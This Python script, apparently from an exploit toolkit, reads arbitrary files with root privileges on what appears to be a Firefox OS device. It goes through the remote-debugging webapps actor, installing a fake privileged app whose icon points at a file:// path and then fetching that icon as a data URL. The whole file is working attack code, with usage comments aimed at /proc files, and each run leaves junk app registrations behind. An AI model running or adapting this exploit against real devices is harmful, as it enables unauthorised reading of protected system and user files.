# Batch root-read helper (installs a fresh app per read; grows the registry).
# Prefer rr.py for repeated reads. See ../README.md.
#
# Copy to /tmp with rdp_bridge.py running:
#   LIMIT=3000 python3 -I /tmp/readroot.py /proc/self/status /proc/mounts ...
import sys, json, base64, time, os
sys.path.insert(0, '/tmp')
from bridge_client import req

base = int(time.time()) % 100000
n = [0]

def readfile(path, timeout=40):
    n[0] += 1
    i = n[0]
    appid = "rd%d_%d" % (base, i)
    origin = "app://" + appid
    mu = origin + "/manifest.webapp"
    man = {"name": "FR", "version": "1.0", "launch_path": "/index.html",
           "type": "privileged", "icons": {"128": "file://" + path}}
    params = {"appId": appid, "manifest": man,
              "metadata": {"origin": origin, "manifestURL": mu, "installOrigin": origin}}
    r = req({"op": "webapps", "type": "install", "params": params,
             "want": ["appId", "error"], "timeout": 20})
    if not any("appId" in p for p in r.get("packets", [])):
        return None, "install failed: " + json.dumps(r)[:200]
    r = req({"op": "webapps", "type": "getIconAsDataURL",
             "params": {"manifestURL": mu, "size": 128},
             "want": ["url", "error", "noIcon"], "timeout": timeout})
    url = None
    for p in r.get("packets", []):
        if "url" in p:
            url = p["url"]
        if p.get("error"):
            return None, "actor err " + str(p)[:200]
        if p.get("noIcon"):
            return None, "noIcon"
    if url is None:
        return None, "no url: " + json.dumps(r)[:200]
    if isinstance(url, dict) and url.get("type") == "longString":
        actor, length, chunks, s = url["actor"], url["length"], [], 0
        while s < length:
            e = min(s + 262144, length)
            rr = req({"op": "raw", "to": actor, "type": "substring",
                      "params": {"start": s, "end": e}, "want": ["substring"], "timeout": 30})
            sub = next((o["substring"] for o in rr.get("packets", []) if "substring" in o), "")
            if not sub:
                break
            chunks.append(sub)
            s = e
        url = "".join(chunks)
    if not isinstance(url, str):
        return None, "url type " + str(type(url))
    if "," in url:
        head, b64 = url.split(",", 1)
        try:
            return base64.b64decode(b64), head
        except Exception as e:
            return None, "b64 " + str(e)
    return url.encode(), "raw"

def show(path, limit=3000, text=True):
    data, meta = readfile(path)
    print("\n===== %s (%s)" % (path, meta))
    if data is None:
        print("  FAIL", meta)
        return None
    print("  bytes:", len(data))
    if text:
        s = data.decode("utf-8", "replace")
        # Limit the console preview while returning the full decoded text.
        print(s[:limit])
        return s
    return data

if __name__ == "__main__":
    for p in sys.argv[1:]:
        show(p, int(os.environ.get("LIMIT", "3000")))
